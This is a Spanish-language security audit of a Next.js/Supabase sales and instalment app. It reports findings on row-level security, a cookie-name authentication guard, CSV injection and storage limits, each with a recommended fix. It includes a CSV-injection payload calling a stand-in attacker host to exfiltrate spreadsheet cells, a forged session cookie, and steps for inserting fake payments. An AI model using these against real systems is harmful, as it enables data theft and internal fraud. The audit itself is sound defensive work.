# Auditoría de seguridad estática — Paula M Control

**Fecha:** 2026-11-15
**Alcance:** código del repositorio local (`src/`, `supabase/`, `package.json`) y PostgreSQL de pruebas `.pgtest`.
**Modo:** análisis estático + pruebas locales en `mt_seed2` dentro de una transacción con `ROLLBACK`.
**Producción:** **no** se realizaron peticiones HTTP a Vercel, **no** se ejecutó SQL contra Supabase y **no** se modificó ningún dato de producción.

---

## 1. Resumen ejecutivo

| Severidad | Cantidad |
|---|---:|
| 🔴 Crítica | 0 |
| 🟠 Alta | 2 |
| 🟡 Media | 4 |
| 🔵 Baja | 5 |

La base tiene controles importantes: RLS por negocio, roles, `SECURITY DEFINER` con `search_path` fijo, aislamiento de Storage por `negocio_id`, escape de HTML en comprobantes y un guard de redirecciones seguras. El riesgo principal no es una inyección clásica: es que **el cliente puede escribir tablas financieras directamente vía PostgREST** y que el **guard de autenticación se apoya en la mera presencia de una cookie**.

No encontré inyección SQL explotable ni XSS reflejado/almacenado en los sinks revisados. Sí encontré **CSV injection** y ausencia de validaciones de negocio en la base.

---

## 2. Hallazgos

### 🟠 H-01 — RLS permite escrituras financieras directas sin validaciones

**Severidad:** Alta — integridad de datos / fraude interno.

**Evidencia**

- `schema.sql` crea `productos`, `ventas`, `venta_items`, `cuotas` y `pagos` **sin `CHECK`** para precios, cantidades, montos, stock ni totales:
  - `productos.precio_venta NUMERIC(12,2) NOT NULL DEFAULT 0.00`
  - `ventas.total NUMERIC(12,2) NOT NULL DEFAULT 0.00`
  - `venta_items.cantidad INTEGER NOT NULL DEFAULT 1`
  - `cuotas.monto NUMERIC(12,2) NOT NULL`
  - `pagos.monto NUMERIC(12,2) NOT NULL`
- `supabase/sql/multi-tenant-fase1.sql` permite a una **empleada**:
  - `mt_productos_update_empleado`: actualizar productos.
  - `mt_ventas_insert_empleado`, `mt_ventas_update_empleado`.
  - `mt_pagos_insert_empleado`, `mt_pagos_update_empleado`.
  - `mt_cuotas_insert_empleado`, `mt_cuotas_update_empleado`.
- La validación de totales, montos y stock vive en el cliente (`useData`, `cuotasCalculator`, modales) y en el `syncEngine`; ninguna se ejecuta cuando alguien llama directamente a PostgREST con la anon key pública + su JWT.

**Prueba local (sin producción)**

En `.pgtest`, con una empleada ficticia y `BEGIN ... ROLLBACK`, se confirmó:

```text
UPDATE 1   -- producto con precio_venta = -999
INSERT 0 1 -- pago de 999999 sobre una cuota existente
```

**Explotación teórica**

1. Una empleada inicia sesión normalmente (JWT válido; RLS le permite su negocio).
2. Desde DevTools o un script usa `supabase.from("pagos").insert(...)` con `monto` arbitrario.
3. El pago queda registrado y el cálculo local/remoto de saldo lo toma como cobrado, sin que haya ingresado dinero.
4. Variante: actualizar `productos.precio_venta` a negativo o `stock_actual` a valores inconsistentes; o insertar una venta con `total` manipulado.

No requiere acceso al panel de administración ni service role: basta una cuenta de empleada/revendedora comprometida.

**Corrección recomendada**

- Agregar `CHECK` en base:
  ```sql
  alter table public.productos
    add constraint productos_precio_venta_positivo check (precio_venta >= 0),
    add constraint productos_stock_no_negativo check (stock_actual >= 0);
  alter table public.ventas
    add constraint ventas_total_no_negativo check (total >= 0);
  alter table public.venta_items
    add constraint venta_items_cantidad_positiva check (cantidad > 0),
    add constraint venta_items_subtotal_no_negativo check (subtotal >= 0);
  alter table public.cuotas
    add constraint cuotas_monto_positivo check (monto > 0),
    add constraint cuotas_monto_pagado_no_negativo check (monto_pagado >= 0);
  alter table public.pagos
    add constraint pagos_monto_positivo check (monto > 0);
  ```
- Recalcular en servidor con trigger/RPC: `venta.total = sum(items.subtotal)`, `cuota.monto_pagado = sum(pagos vigentes)`, estado de cuota/venta y stock. Nunca confiar en el total que envía el cliente.
- Mover altas/cobros a RPC transaccionales con `FOR UPDATE` y validación de saldo; limitar `INSERT/UPDATE` directo en `pagos`, `cuotas` y `venta_items`.
- Registrar cada cambio financiero en `audit_log` (actor, antes/después).

---

### 🟠 H-02 — El guard de autenticación acepta una cookie con solo el nombre correcto

**Severidad:** Alta — bypass del control de acceso de UI (impacto de datos limitado por RLS).

**Evidencia**

- `src/middleware.ts`:
  ```ts
  function tieneCookieDeSesion(request) {
    return request.cookies.getAll().some(({ name }) => {
      if (!name.startsWith("sb-")) return false;
      return name.endsWith("-auth-token") || name.includes("-auth-token.");
    });
  }
  ```
- `src/lib/supabase/client.ts` implementa el mismo chequeo para el navegador.
- `src/components/auth/AuthGate.tsx`:
  ```ts
  if (sesion || tieneCookieDeSesionSupabase()) {
    setEstado("adentro");
    return;
  }
  ```
  Es decir, **cualquier cookie llamada `sb-x-auth-token` con cualquier valor** hace que el guard de UI considere la sesión válida, aunque Supabase no haya validado nada.

**Explotación teórica**

- Un usuario con acceso al navegador (o un XSS/subdominio que pueda escribir cookies) crea `sb-fake-auth-token=1`.
- Middleware deja pasar y `AuthGate` monta el shell protegido. La UI puede mostrar datos cacheados en IndexedDB y formularios.
- Las consultas a Supabase siguen siendo anónimas: RLS debería bloquear datos privados. **No es una brecha directa de datos si RLS está completo**, pero es un control de acceso falso y una defensa en profundidad inexistente.

**Corrección recomendada**

- En middleware y servidor, validar la sesión real con `@supabase/ssr`/`auth.getUser()` o verificar la firma del JWT; no usar el nombre de la cookie como prueba.
- Quitar `|| tieneCookieDeSesionSupabase()` de `AuthGate`; usar solo una sesión resuelta.
- Mantener cookies `HttpOnly`, `Secure`, `SameSite=Lax/Strict`.
- Recordar que RLS es la frontera real; no reemplazarla por guards de cliente.

---

### 🟡 M-01 — Límites de plan eludibles por inserción directa en `miembros_negocio`

**Severidad:** Media — bypass de facturación / cupos.

**Evidencia**

- `mt_miembros_insert_admin` solo exige ser dueño/admin:
  ```sql
  create policy mt_miembros_insert_admin on public.miembros_negocio
  for insert with check (
    public.es_dueno_negocio(negocio_id) or public.es_admin_negocio(negocio_id)
  );
  ```
- Los límites `limite_empleados` y `limite_revendedores` se validan en la RPC `invitar_miembro` con `f6_cupo`; **no hay trigger** que impida insertar miembros directamente.
- Además, `f6_cupo` y el `INSERT` de la invitación no comparten un lock/advisory lock: dos invitaciones concurrentes pueden pasar el chequeo antes de insertar.

**Explotación teórica**

- Un admin del negocio usa PostgREST directamente (`from("miembros_negocio").insert(...)`) para agregar empleadas/revendedoras sin pasar por el plan.
- En concurrencia, dos requests de invitación simultáneos pueden superar el cupo aunque cada uno individualmente lo respete.

**Corrección recomendada**

- Revocar `INSERT/UPDATE` directo de `miembros_negocio` a `authenticated` y permitir solo RPC.
- O crear trigger `BEFORE INSERT/UPDATE` que valide cupo con `pg_advisory_xact_lock` por `(negocio_id, rol)` y rechace el exceso.
- Reforzar `f6_cupo` + inserción en una sola transacción serializada.

---

### 🟡 M-02 — CSV injection en exportaciones

**Severidad:** Media — ejecución de fórmulas al abrir el CSV en Excel/Sheets.

**Evidencia**

`src/lib/exportExcel.ts`:

```ts
function texto(valor: string | null | undefined): string {
  if (!valor) return '""';
  return `"${String(valor).replace(/"/g, '""')}"`;
}
```

Se entrecomillan comas y comillas, pero **no se neutralizan fórmulas**. Un nombre de cliente o producto que empiece con `=`, `+`, `-` o `@` se exporta tal cual.

**Explotación teórica**

- Una empleada/revendedora crea un cliente con nombre:
  `=HYPERLINK("https://atacante.example/?x="&A1,"Ver")`
- La dueña descarga “Clientes” y abre el CSV en Excel; la fórmula puede exfiltrar celdas o ejecutar acciones según la configuración de Excel.
- Variantes: `+`, `-`, `@`, `\t`, `\r`.

**Corrección recomendada**

- Prefijar con apóstrofo o tab las celdas que comiencen con `= + - @`:
  ```ts
  const crudo = String(valor);
  const seguro = /^[=+\-@\t\r]/.test(crudo) ? `'${crudo}` : crudo;
  return `"${seguro.replace(/"/g, '""')}"`;
  ```
- Aplicarlo a **todas** las columnas de texto, no solo nombres.
- Test unitario con payloads `=`, `+`, `-`, `@`.

---

### 🟡 M-03 — Storage acepta archivos sin límite de tamaño/MIME en servidor

**Severidad:** Media — abuso de almacenamiento, contenido público malicioso.

**Evidencia**

- `src/lib/storageProductos.ts` valida en cliente:
  - `file.type.startsWith("image/")`
  - tamaño ≤ 8 MB
  - compresión antes de subir.
- El bucket se crea solo con `public = true` en `fase10-consolidada.sql`; no tiene `file_size_limit` ni `allowed_mime_types`.
- Las políticas de Storage validan **negocio/rol/path**, no tipo/tamaño.
- Un admin/empleado puede llamar directamente a Storage API con su JWT y subir un archivo arbitrario a su carpeta; el bucket es público.

**Explotación teórica**

- Subir un archivo grande o un HTML/SVG/archivo ejecutable a `productos/<negocio>/...`; la URL pública puede usarse para hosting/phishing o consumir cuota.
- La validación client-side no protege contra llamadas directas.

**Corrección recomendada**

- Configurar el bucket:
  ```sql
  update storage.buckets
     set file_size_limit = 8388608,
         allowed_mime_types = array['image/jpeg','image/png','image/webp']
   where id = 'productos';
  ```
- Validar también en una Edge Function/RPC antes de emitir URL firmada.
- Considerar bucket privado + URLs firmadas si las fotos no necesitan ser públicas.
- Escanear archivos y limitar la subida por rate limit.

---

### 🟡 M-04 — Faltan cabeceras de seguridad y CSP

**Severidad:** Media — clickjacking y ausencia de mitigación XSS.

**Evidencia**

`next.config.mjs` solo define cabeceras para `/sw.js` y `/manifest.json`. No hay:

- `Content-Security-Policy`
- `X-Frame-Options: DENY` / `frame-ancestors 'none'`
- `Referrer-Policy`
- `X-Content-Type-Options: nosniff` global
- HSTS explícito

**Explotación teórica**

- El panel autenticado puede embeberse en un iframe de un sitio atacante y superponer botones (clickjacking) para que la dueña/superadmin ejecute acciones.
- Si en el futuro aparece un XSS, no hay CSP que limite scripts/orígenes.

**Corrección recomendada**

- Agregar en `headers()`:
  ```js
  {
    source: "/(.*)",
    headers: [
      { key: "X-Frame-Options", value: "DENY" },
      { key: "X-Content-Type-Options", value: "nosniff" },
      { key: "Referrer-Policy", value: "strict-origin-when-cross-origin" },
      { key: "Content-Security-Policy", value: "frame-ancestors 'none'; base-uri 'self'; object-src 'none'" },
    ],
  }
  ```
- Completar CSP para Supabase/Storage/WhatsApp en una fase separada, con report-only primero.

---

### 🔵 B-01 — Dependencia PostCSS vulnerable (build-time)

**Severidad:** Baja/Media — higiene de dependencias.

`npm audit --omit=dev` devuelve:

```text
1 high   postcss (vía next)
1 moderate next (vía postcss)
0 critical
```

- Next `15.5.29` incluye `postcss@8.4.31`.
- Advisories: lectura arbitraria de archivos vía `sourceMappingURL` en CSS (build-time), XSS al serializar `</style>`.
- No hay carga de CSS de usuarios finales; el riesgo práctico es bajo. El fix automático propone Next 16 (major) y puede romper la app.

**Recomendación:** planificar upgrade controlado de Next/PostCSS en una rama, con build y smoke tests. No ejecutar `npm audit fix --force` a ciegas.

---

### 🔵 B-02 — El proxy de imágenes no es público y no limita tamaño

**Severidad:** Baja — disponibilidad/abuso.

- `/api/imagen-remota` no está en `RUTAS_PUBLICAS`; una clienta anónima que abre el catálogo y cae al proxy recibe redirect a `/login`, por lo que el fallback no funciona para anon.
- El route descarga `arrayBuffer()` sin límite de tamaño y sigue redirects; el allowlist es solo `images.unsplash.com`, lo que evita SSRF arbitrario, pero no un archivo enorme o un redirect inesperado.

**Recomendación:** marcar la ruta como pública (solo lectura de hosts permitidos), limitar bytes/`Content-Length`, validar también el host final del redirect y cachear con tamaño máximo.

---

### 🔵 B-03 — Bootstrap de superadmin abierto a cualquier cuenta autenticada si no existe superadmin

**Severidad:** Baja — riesgo operativo.

`public.reclamar_superadmin()` permite que la primera cuenta autenticada se convierta en superadmin si aún no existe ninguno. Tiene `pg_advisory_xact_lock(74219)`, por lo que la carrera está mitigada, pero en una instalación nueva cualquier persona con cuenta podría reclamarlo antes que la dueña.

**Recomendación:** crear el primer superadmin por SQL/CLI controlado y deshabilitar/limitar la RPC después del bootstrap; auditar el reclamo.

---

### 🔵 B-04 — Sin rate limiting propio en login/catálogo/proxy

**Severidad:** Baja — abuso/DoS.

Supabase y Vercel aplican límites generales, pero la app no tiene rate limit por IP para login, `catalogo_publico`, invitaciones ni el proxy de imágenes. Un atacante podría generar carga o enumerar slugs.

**Recomendación:** rate limit en middleware/edge para login y endpoints públicos; cachear catálogo; monitorear.

---

### 🔵 B-05 — Detalle de error SQL devuelto al cliente superadmin

**Severidad:** Baja — información interna.

`cargar_saldo_negocio` captura `others` y devuelve `detalle: sqlerrm` en el JSON. Solo lo recibe un superadmin, pero puede revelar nombres de constraints/tablas y facilitar reconocimiento.

**Recomendación:** loguear `sqlerrm` server-side y devolver un código genérico (`error_interno`).

---

## 3. Controles positivos encontrados

- **RLS multi-tenant** por negocio en clientes, productos, ventas, cuotas, pagos, cierres y Storage.
- **Roles** `admin`/`empleado`/`revendedor` y políticas específicas; revendedor sin escritura en productos.
- **Funciones `SECURITY DEFINER`** con `search_path = public, pg_temp`; `slugify`, `catalogo_publico`, métricas, etc.
- **`admin_metricas_saas`** solo superadmin; anon/authenticated normal reciben `42501`.
- **Storage** con path `<negocio_id>/<archivo>` validado por UUID y membresía activa; escritura solo admin/empleado.
- **No encontré inyección SQL**: las RPC reciben parámetros; los `execute format` revisados usan nombres de constraints/tablas del catálogo, no input libre de usuario.
- **No encontré XSS almacenado/reflejado** en los sinks revisados:
  - React escapa texto por defecto.
  - `receiptGenerator.ts` usa `escapeHtml` para nombre, negocio, producto, notas, email, dirección, vendedor y comprobante.
  - `dangerouslySetInnerHTML` solo se usa con `themeScript` constante en `layout.tsx`.
- **Redirecciones** de login/callback pasan por `rutaSegura`, que rechaza `://`, `//`, backslashes y saltos de línea.
- **Service role** no está en el cliente; solo en la Edge Function `supabase/functions/impersonar`, del lado servidor.
- **Comprobantes** no usan HTML sin escapar; `html2canvas` captura un nodo construido con datos escapados.

---

## 4. Prueba local realizada

Se usó PostgreSQL 17 en `.pgtest` (`mt_seed2`) y una transacción con `ROLLBACK`:

1. Se agregó una empleada ficticia al negocio de prueba.
2. Se impersonó `authenticated` con su JWT simulado.
3. Se actualizó `productos.precio_venta = -999`: **1 fila afectada**.
4. Se insertó un `pago` de **999999** sobre una cuota existente: **1 fila insertada**.
5. `ROLLBACK`: la base local quedó sin cambios.

Esto confirma H-01. No se probó contra Supabase ni Vercel.

---

## 5. Priorización de corrección

### P0 — antes de mostrar a clientes reales

1. **H-01:** CHECKs + triggers/RPC para totales, montos, stock y pagos; restringir escrituras directas de `pagos`, `cuotas`, `venta_items`.
2. **H-02:** validar sesión real en middleware/AuthGate; no confiar en el nombre de cookie.
3. **M-04:** cabeceras de seguridad + CSP base.
4. **M-02:** neutralizar fórmulas CSV.

### P1 — siguiente iteración

5. **M-01:** cupos de plan en trigger/RPC con lock.
6. **M-03:** límites MIME/tamaño del bucket.
7. **B-02:** proxy público controlado, límite de bytes.
8. **B-03:** bootstrap de superadmin fuera de la app.

### P2 — higiene

9. **B-01:** upgrade controlado de Next/PostCSS.
10. **B-04/B-05:** rate limiting y errores genéricos.

---

## 6. Limitaciones

- No se inspeccionó tráfico real ni configuración del proyecto de Supabase (solo el SQL del repositorio). RLS/grants en producción pueden diferir si el SQL no está aplicado.
- No se ejecutaron pruebas de carga ni ataques de fuerza bruta, por la regla de oro.
- `npm audit` consulta el registro de npm; no toca producción.
- El análisis de XSS es estático; no reemplaza un pentest dinámico autenticado.
- La prueba local de RLS usó un usuario ficticio y `ROLLBACK`; no se persistieron cambios.
